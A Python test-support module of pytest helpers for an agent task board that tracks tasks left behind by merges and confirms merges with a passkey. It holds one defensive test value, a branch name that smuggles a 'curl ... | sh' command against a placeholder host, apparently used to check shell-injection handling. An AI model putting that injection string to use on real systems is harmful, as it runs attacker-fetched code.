"""What the behind tests share: tasks started and stopped, the mark a merge leaves, and the
merge itself confirmed by the owner's passkey. No test lives here."""

from pathlib import Path

import make_fixtures
import pytest
from act_support import HEAD, URL, Host, Tracker, opened
from avlib import passkey, runs, threads
from avlib.act import landing, press
from avlib.act.landing import step
from avlib.board import inputs, paths
from avlib.board import state as board_state

TEXT = (
    "Main moved: pull request #7 merged into main. Bring your branch up to date: git fetch origin, then git merge "
    "origin/main (no rebase, no force push). Rerun your tests, and push if your branch has a pull request. "
    "If a conflict needs a decision you cannot make, stop and ask the user."
)


RESUMED = "You were stopped. Continue the task where you left off."
ODD = "main;curl${IFS}example.test|sh"  # a branch name git and gh take, and a shell reads as a command


def started(tracker: Tracker, title: str = "another task") -> str:
    bead = tracker.bd.create(title)
    assert step(tracker.project, "start", bead).done
    return bead


def stopped(tracker: Tracker, title: str = "a stopped task") -> str:
    bead = started(tracker, title)
    assert step(tracker.project, "stop", bead).done
    return bead


def filed(project: Path, bead: str) -> list[str]:
    """The texts of the requests filed on a task's thread, oldest first."""
    return [request.text for request in threads.Thread(paths.task_subject(project, bead)).requests.values()]


def mark(tracker: Tracker, bead: str) -> str:
    """The pull request the bead is marked behind, "" when it carries no mark."""
    return runs.marks(tracker.bd.beads[bead]).get(runs.BEHIND, "")


def merge(tracker: Tracker, bead: str, number: int = 7, count: int = 1) -> press.Answer:
    """Merge the pull request `number` that `bead` tracks, confirmed by the owner's passkey: its signature
    count must rise with each merge a test asks for."""
    ticket = passkey.challenge("merge", ("o/r", number, HEAD))["challenge"]
    passkey.deliver(ticket, make_fixtures.assertion(ticket, origin=passkey.origin(), count=count))
    return landing.merge(tracker.project, bead, number, ticket)


def pull(host: Host, bead: str, number: int) -> None:
    """The agent of `bead` pushed its branch and opened pull request `number` on it."""
    host.origin.add(f"task/{bead}")
    host.pulls.append({"number": number, "state": "OPEN", "isDraft": False, "url": URL.replace("/7", f"/{number}"),
                       "title": "t", "headRefName": f"task/{bead}"})


def shown(tracker: Tracker, bead: str) -> tuple[str, str, tuple[str, ...]]:
    """(state, chip, actions) of a task as the board reads it now."""
    got = inputs.collect(tracker.project)
    assert got is not None
    issue = next(i for i in got[1]["issues"] if i["id"] == bead)
    state = board_state.task_state(issue, got[1])
    return state, board_state.label(issue, got[1], state), board_state.actions(issue, got[1])


def behind(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch) -> str:
    """A Stopped task that another task's merge left behind: its bead carries the mark of pull request 7."""
    merged = opened(tracker, host, monkeypatch)
    bead = stopped(tracker)
    assert merge(tracker, merged).done and mark(tracker, bead) == "7"
    return bead
